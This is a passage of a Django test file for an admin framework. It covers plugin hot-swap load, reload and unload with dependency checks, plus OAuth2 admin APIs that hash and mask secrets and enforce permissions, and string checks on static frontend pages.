                '    plugin_menus = [\n'
                "        ('热插拔演示', 'layui-icon-app', '/hotswap/demo', 2, 1, None),\n"
                '    ]\n'
                '    plugin_urls = []\n'
                % (version, dependencies)
            )
        # 保证 mtime 变化并清理 pyc，避免重载时复用旧字节码。
        future = time.time() + 5
        self._os.utime(apps_file, (future, future))
        self._shutil.rmtree(self._os.path.join(package_dir, '__pycache__'), ignore_errors=True)
        return '%s.apps' % self.PACKAGE

    def _post_install(self, key, module_path, package=None):
        body = {'key': key, 'module_path': module_path}
        if package:
            body['package'] = package
        return self.client.post(
            '/admin/api/rbac/plugins/install/',
            data=self._json.dumps(body), content_type='application/json',
        )

    def test_code_load_reload_unload_updates_class(self):
        """模块加载/重载/卸载后类对象与缓存同步更新。"""
        from .plugin_loader import (
            get_plugin_meta, is_code_loaded, load_plugin_code,
            reload_plugin_code, unload_plugin_code,
        )
        from .plugins import get_plugin_class

        module_path = '%s.apps' % self.PACKAGE
        cls_v1 = load_plugin_code(self.PLUGIN_KEY, module_path)
        self.assertEqual(cls_v1.plugin_version, '1.0.0')
        self.assertIs(get_plugin_class(self.PLUGIN_KEY), cls_v1)
        self.assertTrue(is_code_loaded(self.PLUGIN_KEY))
        self.assertEqual(get_plugin_meta(self.PLUGIN_KEY)['module_path'], module_path)

        self._write_plugin('2.0.0')
        cls_v2 = reload_plugin_code(self.PLUGIN_KEY)
        self.assertEqual(cls_v2.plugin_version, '2.0.0')
        self.assertIsNot(cls_v2, cls_v1)
        self.assertIs(get_plugin_class(self.PLUGIN_KEY), cls_v2)

        self.assertTrue(unload_plugin_code(self.PLUGIN_KEY))
        self.assertFalse(is_code_loaded(self.PLUGIN_KEY))
        self.assertIsNone(get_plugin_class(self.PLUGIN_KEY))

    def test_reload_failure_restores_old_class(self):
        """重载失败时恢复旧类对象与模块缓存。"""
        from .plugin_loader import is_code_loaded, load_plugin_code, reload_plugin_code
        from .plugins import get_plugin_class

        module_path = '%s.apps' % self.PACKAGE
        cls_v1 = load_plugin_code(self.PLUGIN_KEY, module_path)
        with open(self._os.path.join(self._plugin_dir(), 'apps.py'), 'w', encoding='utf-8') as fh:
            fh.write('this is not valid python !!!\n')
        future = time.time() + 8
        self._os.utime(self._os.path.join(self._plugin_dir(), 'apps.py'), (future, future))
        self._shutil.rmtree(self._os.path.join(self._plugin_dir(), '__pycache__'), ignore_errors=True)

        with self.assertRaises(Exception):
            reload_plugin_code(self.PLUGIN_KEY)
        self.assertIs(get_plugin_class(self.PLUGIN_KEY), cls_v1)
        self.assertTrue(is_code_loaded(self.PLUGIN_KEY))

    def test_url_registry_add_remove_clears_cache(self):
        """插件 URL 注册表增删会刷新 Django URL 缓存。"""
        from django.urls import path
        from django_layuix.rbac import plugins as plugin_module

        def dummy_view(request):
            return None

        with mock.patch.object(plugin_module, 'clear_url_caches') as mocked:
            plugin_module.register_plugin_urls(
                self.PLUGIN_KEY, [path('api/hotswap/', dummy_view, name='hotswap')]
            )
            self.assertEqual(len(plugin_module.get_plugin_urlpatterns()), 1)
            self.assertTrue(mocked.called)
            mocked.reset_mock()
            self.assertTrue(plugin_module.unregister_plugin_urls(self.PLUGIN_KEY))
            self.assertEqual(plugin_module.get_plugin_urlpatterns(), [])
            self.assertTrue(mocked.called)

    def test_install_api_success_and_state_fields(self):
        """安装 API 成功返回明确的安装状态字段并写入注册表。"""
        from .plugin_loader import is_code_loaded

        force_login_with_token(self.client, self.admin)
        module_path = self._write_plugin('1.0.0')
        response = self._post_install(self.PLUGIN_KEY, module_path)
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertEqual(data['install_status'], 'installed')
        self.assertTrue(data['code_loaded'])
        self.assertFalse(data['requires_restart'])
        self.assertEqual(data['module_path'], module_path)
        self.assertEqual(data['installed_version'], '1.0.0')
        self.assertTrue(is_code_loaded(self.PLUGIN_KEY))

        record = PluginRegistry.objects.get(key=self.PLUGIN_KEY)
        self.assertEqual(record.module_path, module_path)
        self.assertEqual(record.installed_version, '1.0.0')
        self.assertFalse(record.requires_restart)
        self.assertIsNotNone(record.code_loaded_at)

    def test_install_api_failure_rolls_back(self):
        """安装失败不残留注册表、类缓存或 URL。"""
        from .plugin_loader import is_code_loaded
        from .plugins import get_plugin_class, get_plugin_urlpatterns

        force_login_with_token(self.client, self.admin)
        response = self._post_install('bad_plugin_xyz', 'no_such_module_for_hotswap')
        self.assertEqual(response.status_code, 400)
        self.assertFalse(PluginRegistry.objects.filter(key='bad_plugin_xyz').exists())
        self.assertIsNone(get_plugin_class('bad_plugin_xyz'))
        self.assertFalse(is_code_loaded('bad_plugin_xyz'))
        self.assertEqual(get_plugin_urlpatterns(), [])

    def test_dependency_cycle_detection(self):
        """依赖图环检测覆盖相互依赖与无环场景。"""
        from .plugins import detect_dependency_cycles, find_dependents

        cycles = detect_dependency_cycles([
            {'key': 'alpha', 'dependencies': 'plugin:beta'},
            {'key': 'beta', 'dependencies': 'plugin:alpha'},
            {'key': 'gamma', 'dependencies': 'plugin:alpha'},
        ])
        self.assertTrue(cycles)
        self.assertTrue(any('alpha' in cycle and 'beta' in cycle for cycle in cycles))
        self.assertEqual(detect_dependency_cycles([
            {'key': 'alpha', 'dependencies': 'plugin:gamma'},
            {'key': 'gamma', 'dependencies': ''},
        ]), [])
        self.assertEqual(find_dependents('alpha', [
            {'key': 'alpha', 'dependencies': ''},
            {'key': 'beta', 'dependencies': 'plugin:alpha'},
            {'key': 'gamma', 'dependencies': 'plugin:beta'},
        ]), ['beta'])

    def test_install_rejects_dependency_cycle(self):
        """安装形成依赖环的插件应失败并回滚。"""
        from .plugin_loader import is_code_loaded
        from .plugins import install_plugin

        register_plugin(
            key='cycle_alpha', name='循环依赖方',
            dependencies='plugin:%s' % self.PLUGIN_KEY,
        )
        module_path = self._write_plugin(
            '1.0.0', dependencies="('plugin:cycle_alpha',)"
        )
        data, error = install_plugin(self.PLUGIN_KEY, module_path)
        self.assertIsNone(data)
        self.assertIn('环', error)
        self.assertFalse(PluginRegistry.objects.filter(key=self.PLUGIN_KEY).exists())
        self.assertFalse(is_code_loaded(self.PLUGIN_KEY))

    def test_unload_api_returns_hotswap_fields(self):
        """完整卸载返回 code_unloaded/menus_removed 并清除注册行。"""
        from .plugin_loader import is_code_loaded
        from .plugins import install_plugin

        force_login_with_token(self.client, self.admin)
        module_path = self._write_plugin('1.0.0')
        data, error = install_plugin(self.PLUGIN_KEY, module_path)
        self.assertIsNone(error)
        self.assertIsNotNone(data)

        response = self.client.post('/admin/api/rbac/plugins/%s/unload/' % self.PLUGIN_KEY)
        self.assertEqual(response.status_code, 200)
        result = response.json()['data']
        self.assertTrue(result['unloaded'])
        self.assertTrue(result['code_unloaded'])
        self.assertGreaterEqual(result['menus_removed'], 1)
        self.assertFalse(result['requires_restart'])
        self.assertFalse(PluginRegistry.objects.filter(key=self.PLUGIN_KEY).exists())
        self.assertFalse(Menu.objects.filter(plugin_key=self.PLUGIN_KEY).exists())
        self.assertFalse(is_code_loaded(self.PLUGIN_KEY))

    def test_unload_refuses_when_dependents_exist(self):
        """存在依赖方时拒绝卸载并返回依赖列表。"""
        from .plugins import full_unload_plugin

        register_plugin(key=self.PLUGIN_KEY, name='被依赖插件')
        register_plugin(
            key='cycle_alpha', name='依赖方',
            dependencies='plugin:%s' % self.PLUGIN_KEY,
        )
        result, error = full_unload_plugin(self.PLUGIN_KEY)
        self.assertIsNotNone(error)
        self.assertIn('cycle_alpha', error)
        self.assertEqual(result['dependents'], ['cycle_alpha'])
        self.assertTrue(result['requires_restart'])
        self.assertFalse(result['code_unloaded'])
        self.assertTrue(PluginRegistry.objects.filter(key=self.PLUGIN_KEY).exists())

    def test_reload_api_uses_code_reload_when_loaded(self):
        """代码已加载时 reload API 执行代码级重载。"""
        from .plugins import get_plugin_class, install_plugin

        force_login_with_token(self.client, self.admin)
        module_path = self._write_plugin('1.0.0')
        data, error = install_plugin(self.PLUGIN_KEY, module_path)
        self.assertIsNone(error)

        self._write_plugin('3.0.0')
        response = self.client.post('/admin/api/rbac/plugins/%s/reload/' % self.PLUGIN_KEY)
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json()['data']['code_reloaded'])
        self.assertEqual(get_plugin_class(self.PLUGIN_KEY).plugin_version, '3.0.0')

    def test_reload_api_falls_back_for_legacy_plugin(self):
        """无 module_path 的旧插件回退到启停重载。"""
        force_login_with_token(self.client, self.admin)
        register_plugin(key='legacy_plugin', name='旧插件')
        PluginRegistry.objects.filter(key='legacy_plugin').update(validation_error='')
        set_plugin_active('legacy_plugin', True)

        response = self.client.post('/admin/api/rbac/plugins/legacy_plugin/reload/')
        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json()['data']['code_reloaded'])


    def test_enable_disable_api_and_dependency_guard(self):
        """插件启停 API 可切换状态，并阻止停用仍有启用依赖方的插件。"""
        force_login_with_token(self.client, self.admin)
        self.addCleanup(unregister_plugin, 'toggle_plugin')
        self.addCleanup(unregister_plugin, 'dep_parent')
        self.addCleanup(unregister_plugin, 'dep_child')
        register_plugin(key='toggle_plugin', name='启停测试')
        PluginRegistry.objects.filter(key='toggle_plugin').update(validation_error='')

        response = self.client.post('/admin/api/rbac/plugins/toggle_plugin/enable/')
        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json()['data']['is_active'])
        response = self.client.post('/admin/api/rbac/plugins/toggle_plugin/disable/')
        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json()['data']['is_active'])
        response = self.client.post('/admin/api/rbac/plugins/toggle_plugin/disable/')
        self.assertEqual(response.status_code, 200)
        self.assertFalse(response.json()['data']['changed'])

        register_plugin(key='dep_parent', name='依赖父插件')
        register_plugin(
            key='dep_child', name='依赖子插件',
            dependencies=('plugin:dep_parent',),
        )
        PluginRegistry.objects.filter(
            key__in=('dep_parent', 'dep_child')
        ).update(validation_error='')
        set_plugin_active('dep_parent', True)
        set_plugin_active('dep_child', True)

        response = self.client.post('/admin/api/rbac/plugins/dep_parent/disable/')
        self.assertEqual(response.status_code, 400)
        self.assertIn('dep_child', response.json()['data']['dependents'])


class OAuth2AdminTests(TestCase):
    """OAuth2 管理 API 与静态管理页：权限、脱敏、轮换和前端契约。"""
    CLIENTS_URL = '/admin/api/rbac/oauth2/admin/clients/'
    TOKENS_URL = '/admin/api/rbac/oauth2/admin/tokens/'
    DEVICES_URL = '/admin/api/rbac/oauth2/admin/device-codes/'

    def setUp(self):
        import json
        from datetime import timedelta

        from django.utils import timezone

        from .models import OAuth2DeviceCode, OAuth2Token

        self.json = json
        self.timedelta = timedelta
        self.timezone = timezone
        self.OAuth2DeviceCode = OAuth2DeviceCode
        self.OAuth2Token = OAuth2Token
        self.User = get_user_model()
        self.admin = self.User.objects.create_superuser(
            username='oauth2-admin', password='pass12345',
            email='oauth2-admin@example.com',
        )
        force_login_with_token(self.client, self.admin)

    def _client_payload(self, client_id='managed-client', secret='plain-secret'):
        return {
            'client_id': client_id,
            'name': '受管客户端',
            'client_secret': secret,
            'redirect_uris': ['https://client.example/callback'],
            'grant_types': ['authorization_code', 'refresh_token'],
            'scopes': ['openid', 'profile'],
            'status': True,
        }

    def _create_token(self, client, family, user=None):
        access_jti = '%s.%s' % (family, 'a' * 32)
        refresh_jti = '%s.%s' % (family, 'r' * 32)
        self.OAuth2Token.objects.create(
            access_jti=access_jti, refresh_jti=refresh_jti, client=client,
            user=user, scopes=['read'],
            expires_at=self.timezone.now() + self.timedelta(hours=1),
            refresh_expires_at=self.timezone.now() + self.timedelta(days=1),
        )
        return access_jti, refresh_jti

    def test_create_public_client_rejects_secret_and_confidential_requires_secret(self):
        """公开客户端不带 secret 创建成功，带 secret 400；机密客户端无 secret 400。"""
        payload = self._client_payload(secret='')
        payload.update(client_id='public-admin-client', is_public=True)
        response = self.client.post(
            self.CLIENTS_URL, self.json.dumps(payload), content_type='application/json',
        )
        self.assertEqual(response.status_code, 200, response.content[:200])
        row = OAuth2Client.objects.get(client_id='public-admin-client')
        self.assertTrue(row.is_public)
        self.assertEqual(row.client_secret_hash, '')
        self.assertTrue(response.json()['data']['is_public'])
        self.assertFalse(response.json()['data']['secret_hash'])

        with_secret = dict(payload, client_id='public-with-secret', client_secret='must-not-pass')
        bad = self.client.post(
            self.CLIENTS_URL, self.json.dumps(with_secret), content_type='application/json',
        )
        self.assertEqual(bad.status_code, 400)
        self.assertFalse(OAuth2Client.objects.filter(client_id='public-with-secret').exists())

        confidential = self._client_payload(secret='')
        confidential['client_id'] = 'confidential-no-secret'
        confidential['is_public'] = False
        bad_confidential = self.client.post(
            self.CLIENTS_URL, self.json.dumps(confidential), content_type='application/json',
        )
        self.assertEqual(bad_confidential.status_code, 400)
        self.assertFalse(
            OAuth2Client.objects.filter(client_id='confidential-no-secret').exists()
        )

    def test_update_client_switches_public_and_confidential_status(self):
        """管理 API 更新可切公开（清空 hash）与切机密（配 secret）。"""
        row = OAuth2Client.objects.create(
            client_id='switchable-client', name='可切换',
            client_secret_hash=hash_client_secret('old-secret'),
            redirect_uris=['https://client.example/cb'],
            grant_types=['authorization_code'], scopes=['read'], status=True,
        )
        url = '%s%s/update/' % (self.CLIENTS_URL, row.client_id)

        to_public = self.client.post(
            url, self.json.dumps({'is_public': True}), content_type='application/json',
        )
        self.assertEqual(to_public.status_code, 200, to_public.content[:200])
        row.refresh_from_db()
        self.assertTrue(row.is_public)
        self.assertEqual(row.client_secret_hash, '')
        self.assertTrue(to_public.json()['data']['is_public'])
        self.assertFalse(to_public.json()['data']['secret_hash'])

        with_secret = self.client.post(
            url, self.json.dumps({'client_secret': 'not-allowed'}),
            content_type='application/json',
        )
        self.assertEqual(with_secret.status_code, 400)

        missing_secret = self.client.post(
            url, self.json.dumps({'is_public': False}), content_type='application/json',
        )
        self.assertEqual(missing_secret.status_code, 400)

        to_confidential = self.client.post(
            url,
            self.json.dumps({'is_public': False, 'client_secret': 'new-secret'}),
            content_type='application/json',
        )
        self.assertEqual(to_confidential.status_code, 200, to_confidential.content[:200])
        row.refresh_from_db()
        self.assertFalse(row.is_public)
        self.assertEqual(row.client_secret_hash, hash_client_secret('new-secret'))
        self.assertFalse(to_confidential.json()['data']['is_public'])
        self.assertTrue(to_confidential.json()['data']['secret_hash'])

    def test_admin_endpoints_require_oauth2_manage_permission(self):
        """未授权用户访问客户端、令牌、设备码管理 API 均返回 403。"""
        plain = self.User.objects.create_user(username='oauth2-plain', password='pass12345')
        force_login_with_token(self.client, plain)

        for url in (self.CLIENTS_URL, self.TOKENS_URL, self.DEVICES_URL):
            response = self.client.get(url)
            self.assertEqual(response.status_code, 403)
        create = self.client.post(
            self.CLIENTS_URL,
            self.json.dumps(self._client_payload()),
            content_type='application/json',
        )
        self.assertEqual(create.status_code, 403)

    def test_create_client_hashes_secret_and_list_masks_hash(self):
        """创建后 secret 以哈希落库，列表仅返回布尔标记不暴露原文或哈希。"""
        payload = self._client_payload(secret='secret-to-hash')
        response = self.client.post(
            self.CLIENTS_URL, self.json.dumps(payload), content_type='application/json'
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['code'], 200)
        row = OAuth2Client.objects.get(client_id=payload['client_id'])
        self.assertEqual(row.client_secret_hash, hash_client_secret('secret-to-hash'))
        self.assertNotEqual(row.client_secret_hash, 'secret-to-hash')

        listing = self.client.get(self.CLIENTS_URL)
        self.assertEqual(listing.status_code, 200)
        item = listing.json()['data']['list'][0]
        self.assertEqual(item['client_id'], payload['client_id'])
        self.assertEqual(item['name'], payload['name'])
        self.assertEqual(item['redirect_uris'], payload['redirect_uris'])
        self.assertEqual(item['grant_types'], payload['grant_types'])
        self.assertEqual(item['scopes'], payload['scopes'])
        self.assertTrue(item['status'])
        self.assertTrue(item['secret_hash'])
        self.assertIn('create_time', item)
        body = self.json.dumps(listing.json())
        self.assertNotIn(row.client_secret_hash, body)
        self.assertNotIn('secret-to-hash', body)

        duplicate = self.client.post(
            self.CLIENTS_URL, self.json.dumps(payload), content_type='application/json'
        )
        self.assertEqual(duplicate.status_code, 400)
        invalid = self.client.post(
            self.CLIENTS_URL,
            self.json.dumps(dict(self._client_payload(client_id='invalid-client'), scopes='openid')),
            content_type='application/json',
        )
        self.assertEqual(invalid.status_code, 400)

    def test_update_client_and_rotate_secret(self):
        """更新白名单字段；提供 secret 时轮换哈希，留空时保持不变。"""
        row = OAuth2Client.objects.create(
            client_id='updatable-client', name='原始名称',
            client_secret_hash=hash_client_secret('old-secret'),
            redirect_uris=['https://old.example/cb'],
            grant_types=['authorization_code'], scopes=['read'], status=True,
        )
        old_hash = row.client_secret_hash
        update = self.client.post(
            '%s%s/update/' % (self.CLIENTS_URL, row.client_id),
            self.json.dumps({
                'redirect_uris': ['https://new.example/cb'],
                'grant_types': ['authorization_code', 'refresh_token'],
                'scopes': ['read', 'write'],
                'status': False,
                'client_secret': 'new-secret',
            }),
            content_type='application/json',
        )
        self.assertEqual(update.status_code, 200)
        row.refresh_from_db()
        self.assertEqual(row.redirect_uris, ['https://new.example/cb'])
        self.assertEqual(row.grant_types, ['authorization_code', 'refresh_token'])
        self.assertEqual(row.scopes, ['read', 'write'])
        self.assertFalse(row.status)
        self.assertEqual(row.client_secret_hash, hash_client_secret('new-secret'))
        self.assertNotEqual(row.client_secret_hash, old_hash)

        keep = self.client.post(
            '%s%s/update/' % (self.CLIENTS_URL, row.client_id),
            self.json.dumps({'status': True}), content_type='application/json',
        )
        self.assertEqual(keep.status_code, 200)
        row.refresh_from_db()
        self.assertTrue(row.status)
        self.assertEqual(row.client_secret_hash, hash_client_secret('new-secret'))

    def test_token_revoke_sets_revoked_at_and_supports_prefix(self):
        """按完整 jti 或列表前缀撤销后，同族令牌 revoked_at 均非空。"""
        client = OAuth2Client.objects.create(
            client_id='token-client', name='令牌客户端',
            client_secret_hash=hash_client_secret('token-secret'),
        )
        access_jti, refresh_jti = self._create_token(client, 'family-one', self.admin)
        self.OAuth2Token.objects.create(
            access_jti='family-one.%s' % ('b' * 32), refresh_jti=None,
            client=client, user=self.admin, scopes=['read'],
            expires_at=self.timezone.now() + self.timedelta(hours=1),
        )
        response = self.client.post(
            '%s%s/revoke/' % (self.TOKENS_URL, refresh_jti),
            {}, content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        rows = list(self.OAuth2Token.objects.filter(client=client))
        self.assertEqual(len(rows), 2)
        self.assertTrue(all(row.revoked_at is not None for row in rows))

        prefix_access_jti, _ = self._create_token(client, 'family-two', self.admin)
        prefix_response = self.client.post(
            '%s%s/revoke/' % (self.TOKENS_URL, prefix_access_jti[:8]),
            {}, content_type='application/json',
        )
        self.assertEqual(prefix_response.status_code, 200)
        self.assertTrue(
            self.OAuth2Token.objects.filter(access_jti=prefix_access_jti).first().revoked_at
        )
        listing = self.client.get(self.TOKENS_URL)
        self.assertEqual(listing.status_code, 200)
        body = self.json.dumps(listing.json())
        self.assertNotIn(access_jti, body)
        self.assertNotIn(refresh_jti, body)
        self.assertIn(access_jti[:8], body)

    def test_device_code_list_masks_device_code(self):
        """设备码列表允许展示 user_code，但 device_code 仅返回前缀。"""
        client = OAuth2Client.objects.create(
            client_id='device-client', name='设备客户端',
            client_secret_hash=hash_client_secret('device-secret'),
        )
        full_device_code = 'dev-' + 'x' * 60
        self.OAuth2DeviceCode.objects.create(
            device_code=full_device_code, user_code='ABCD-EFGH', client=client,
            scopes=['read'], status='pending',
            verification_uri='http://testserver/device/verify',
            expires_at=self.timezone.now() + self.timedelta(minutes=10),
        )
        response = self.client.get(self.DEVICES_URL)
        self.assertEqual(response.status_code, 200)
        item = response.json()['data']['list'][0]
        self.assertEqual(item['client_id'], 'device-client')
        self.assertEqual(item['user_code'], 'ABCD-EFGH')
        self.assertEqual(item['device_code_prefix'], full_device_code[:8])
        self.assertEqual(item['status'], 'pending')
        self.assertEqual(item['verification_uri'], 'http://testserver/device/verify')
        self.assertIn('expires_at', item)
        body = self.json.dumps(response.json())
        self.assertNotIn(full_device_code, body)

    def test_page_dom_ids_and_i18n_keys_are_complete(self):
        """页面关键 DOM id 存在，oauth2Settings.* 中英文键一致且全部被页面使用。"""
        root = Path(__file__).resolve().parents[2]
        page_path = root / 'django_layuix/static/layui/pages/oauth2-settings.html'
        i18n_path = root / 'django_layuix/static/layui/js/i18n.js'
        page = page_path.read_text(encoding='utf-8')
        i18n = i18n_path.read_text(encoding='utf-8')

        for dom_id in (
            'main-content', 'oauth2LiveStatus', 'oauth2Error',
            'oauth2ClientsHeading', 'oauth2ClientForm', 'oauth2ClientRows',
            'oauth2ClientId', 'oauth2ClientName', 'oauth2ClientPublic', 'oauth2ClientSecret',
            'oauth2RedirectUris', 'oauth2GrantTypes', 'oauth2Scopes',
            'oauth2ClientStatus', 'oauth2ClientSubmit', 'oauth2TokenRows',
            'oauth2DeviceRows',
        ):
            self.assertIn('id="%s"' % dom_id, page)

        dictionaries = {'zh': set(), 'en': set()}
        current = None
        key_pattern = re.compile(r"^\s*['\"](oauth2Settings\.[^'\"]+)['\"]\s*:")
        for line in i18n.splitlines():
            stripped = line.strip()
            if stripped.startswith("'zh-hans': {"):
                current = 'zh'
                continue
            if stripped.startswith("'en': {"):
                current = 'en'
                continue
            match = key_pattern.match(line)
            if current and match:
                dictionaries[current].add(match.group(1))
        self.assertTrue(dictionaries['zh'])
        self.assertEqual(dictionaries['zh'], dictionaries['en'])

        used_keys = set(re.findall(r"\bt\(\s*'(oauth2Settings\.[^']+)'", page))
        self.assertEqual(used_keys, dictionaries['zh'])
        for key in ('oauth2Settings.publicClientLabel', 'oauth2Settings.publicClientBadge'):
            self.assertIn(key, dictionaries['zh'])
            self.assertIn(key, dictionaries['en'])
        self.assertIn('name="is_public"', page)
        self.assertNotIn('window.alert', page)

    def test_oauth2_layout_uses_global_tokens_and_full_list(self):
        root = Path(__file__).resolve().parents[2]
        page = (root / 'django_layuix/static/layui/pages/oauth2-settings.html').read_text(
            encoding='utf-8'
        )
        for token in (
            'class="oauth2-form layui-form"',
            '.oauth2-form { display: grid; grid-template-columns: repeat(2, minmax(0, 1fr))',
            'oauth2-field--full',
            'justify-content: flex-end',
            'var(--space-6)',
            'var(--card-shadow)',
            'lay-skin="switch"',
            "lay-text=\"{{ t('common.yes') }}|{{ t('common.no') }}\"",
            "lay-text=\"{{ t('oauth2Settings.enabled') }}|{{ t('oauth2Settings.disabled') }}\"",
            'function syncSwitches()',
            "layui.form.render('checkbox')",
            'LayuiUI.syncSwitchHints',
            'var(--table-min-height)',
            'LIST_QUERY',
            'id="oauth2ClientsCount"',
            'id="oauth2TokensCount"',
            'id="oauth2DevicesCount"',
            'class="oauth2-field oauth2-field--switch"',
            '.oauth2-field--switch { display: flex; align-items: center;',
            '.oauth2-field--switch label { flex: 0 0 auto; }',
        ):
            with self.subTest(token=token):
                self.assertIn(token, page)
        self.assertEqual(page.count('lay-skin="switch"'), 2)
        self.assertNotIn('.oauth2-switch input[type="checkbox"]::before', page)
        self.assertNotIn('class="oauth2-sr-only"', page)
        self.assertNotIn('class="oauth2-header"', page)
        self.assertNotIn('oauth2-badge is-unknown', page)


class FrontendVisibilityTests(SimpleTestCase):
    """验证后端已实现的多租户与批量任务功能在前端具备可见入口。"""

    TENANT_PAGE = 'tenant-settings.html'
    BATCH_PAGE = 'batch-task.html'

    def setUp(self):
        self.root = Path(__file__).resolve().parents[2]
        self.pages_dir = self.root / 'django_layuix/static/layui/pages'
        self.js_dir = self.root / 'django_layuix/static/layui/js'
        self.command_path = (
            self.root / 'django_layuix/rbac/management/commands/init_menu.py'
        )

    def _read(self, path):
        """读取 UTF-8 文本文件，避免测试依赖当前工作目录。"""
        return path.read_text(encoding='utf-8-sig')

    def test_send_dialog_events_bound_once_at_module_level(self):
        """发送弹窗的 form.on 必须全局只绑定一次，避免重复打开累积回调。"""
        source = self._read(self.pages_dir / 'message.html')
        self.assertEqual(source.count("form.on('select(sendTypeSelect)'"), 1)
        self.assertEqual(source.count("form.on('select(sendTemplateSelect)'"), 1)
        self.assertIn('var sendDialogHandlers = {}', source)
        self.assertIn('sendDialogHandlers.onTypeChange = updateByType', source)
        self.assertIn('end: function()', source)

    def test_config_boolean_uses_shared_truthy_helper(self):
        """系统配置列表/查看/编辑统一用真值函数，兼容 '1' 与 'true'。"""
        source = self._read(self.pages_dir / 'config.html')
        self.assertIn('function isConfigTruthy(value)', source)
        # 兼容历史多种真值写法（1/true/yes/on 与中文）
        self.assertIn("'1', 'true', 'yes', 'on', 'active', '是', '启用'", source)
        # 列表、查看弹窗、编辑回显三处都应使用统一函数
        self.assertGreaterEqual(source.count('isConfigTruthy('), 4)

    def test_static_pages_exist_with_key_dom_ids(self):
        """两个静态页面存在且包含关键 DOM id。"""
        expected = {
            self.TENANT_PAGE: (
                'main-content', 'tenantLiveStatus', 'tenantError',
                'tenantCurrentHeading', 'tenantEnabledValue', 'tenantCurrentValue',
                'tenantAvailableValue', 'tenantSwitchSelect', 'tenantSwitchButton',
                'tenantTableRows', 'tenantForm', 'tenantFormTitle',
                'tenantFormError', 'tenantId', 'tenantCode', 'tenantName',
                'tenantDescription', 'tenantStatus', 'tenantSubmit', 'tenantReset',
            ),
            self.BATCH_PAGE: (
                'main-content', 'batchLiveStatus', 'batchError',
                'batchListHeading', 'batchStatusFilter', 'batchRefreshButton',
                'batchTableRows', 'batchCreateButton', 'batchMetrics',
                'batchStatusChart', 'batchProgressChart', 'batchFormTpl',
                'batchTaskKey', 'batchTaskName', 'batchStatus', 'batchTotal',
                'batchCompleted', 'batchPercent', 'batchMessage', 'batchFormError',
            ),
        }
        for filename, dom_ids in expected.items():
            page_path = self.pages_dir / filename
            self.assertTrue(page_path.is_file(), '缺少页面: %s' % filename)
            page = self._read(page_path)
            for dom_id in dom_ids:
                self.assertIn('id="%s"' % dom_id, page, '%s 缺少 id=%s' % (filename, dom_id))
            self.assertIn('renderI18n();', page)
            self.assertIn('inheritTheme', page)
            self.assertNotIn('window.alert', page)

    def test_tenant_page_matches_global_style_and_switch_contract(self):
        """租户页与 OAuth2 使用同一套设计 token、Layui 开关和全量列表契约。"""
        page = self._read(self.pages_dir / 'tenant-settings.html')
        for token in (
            'class="tenant-form layui-form"',
            '<title data-i18n="tenantSettings.title">',
            'grid-template-columns: repeat(2, minmax(0, 1fr))',
            'tenant-field--full',
            'justify-content: flex-end',
            'var(--space-6)',
            'var(--card-shadow)',
            'var(--table-min-height)',
            'lay-skin="switch"',
            "lay-text=\"{{ t('tenantSettings.enabled') }}|{{ t('tenantSettings.disabled') }}\"",
            'function syncSwitches()',
            "layui.form.render('checkbox')",
            'LayuiUI.syncSwitchHints',
            'LIST_QUERY',
            'id="tenantListCount"',
            '.tenant-switch-panel { display: flex; flex-wrap: nowrap;',
            'class="tenant-switch-fields"',
            'class="field-help"',
            'data-tips="{{ t(\'tenantSettings.switchSelectHint\') }}"',
            'class="tenant-field tenant-field--switch"',
            '.tenant-field--switch { display: flex; align-items: center;',
            '<dt data-i18n="tenantSettings.statusLabel">',
            'isTrue(payload.tenant.status)',
            'id="tenantFeatureEnabledValue"',
            "t('tenantSettings.featureEnabled')",
            "t('tenantSettings.featureHint')",
            'isTrue(payload.enabled)',
        ):
            with self.subTest(token=token):
                self.assertIn(token, page)
        self.assertNotIn('class="tenant-sr-only"', page)
        self.assertNotIn('.tenant-header', page)
        self.assertNotIn('statusSelect', page)

    def test_pages_registered_in_page_permissions(self):
        """两个页面已注册到后端页面权限目录。"""
        from .permission_registry import PAGE_PERMISSIONS

        self.assertEqual(
            PAGE_PERMISSIONS['/static/layui/pages/tenant-settings.html'],
            'tenant:manage',
        )
        self.assertEqual(
            PAGE_PERMISSIONS['/static/layui/pages/batch-task.html'],
            'batch:view',
        )

    def test_init_menu_source_contains_new_menu_entries(self):
        """init_menu 源码包含两个新菜单的路径与权限码。"""
        source = self._read(self.command_path)
        self.assertIn('/static/layui/pages/tenant-settings.html', source)
        self.assertIn("'tenant:manage'", source)
        self.assertIn('/static/layui/pages/batch-task.html', source)
        self.assertIn("'batch:view'", source)
        self.assertIn("self._ensure_tenant_and_batch_menus()", source)

    def test_common_js_has_new_page_permissions_without_stale_login_page(self):
        """common.js 注册新页面权限，并清理不存在的静态 login.html 映射。"""
        common = self._read(self.js_dir / 'common.js')
        self.assertIn("'/static/layui/pages/tenant-settings.html': 'tenant:manage'", common)
        self.assertIn("'/static/layui/pages/batch-task.html': 'batch:view'", common)
        self.assertNotIn('/static/layui/pages/login.html', common)
        self.assertIn("'/static/layui/pages/register.html'", common)
        self.assertIn("'/static/layui/pages/404.html'", common)

    def test_settings_pages_drop_redundant_headers_and_fix_oidc_status(self):
        """OAuth2/OIDC/租户/批量页移除冗余页头，OIDC 使用统一成功码。"""
        pages = (
            ('oauth2-settings.html', 'class="oauth2-header"'),
            ('tenant-settings.html', 'class="tenant-header"'),
            ('batch-task.html', 'class="batch-header"'),
        )
        for filename, marker in pages:
            page = self._read(self.pages_dir / filename)
            self.assertNotIn(marker, page)
            self.assertIn('class="sr-only"', page)

        oidc = self._read(self.pages_dir / 'oidc-settings.html')
        self.assertNotIn('oidc-heading', oidc)
        self.assertNotIn('oidc-header', oidc)
        self.assertIn('oidc-card-head', oidc)
        heading_index = oidc.index('oidcCurrentKeyHeading')
        rotate_index = oidc.index('id="oidcRotateBtn"')
        self.assertLess(heading_index, rotate_index)
        self.assertNotIn('res.code !== 0', oidc)
        self.assertIn('res.code !== 200', oidc)

    def test_plugin_dependencies_uses_standard_dialogs_and_permissions(self):
        """插件依赖页使用统一弹窗、权限门控与规范化错误处理。"""
        page = self._read(self.pages_dir / 'plugin-dependencies.html')
        views = (self.root / 'django_layuix/rbac/views.py').read_text(
            encoding='utf-8-sig'
        )
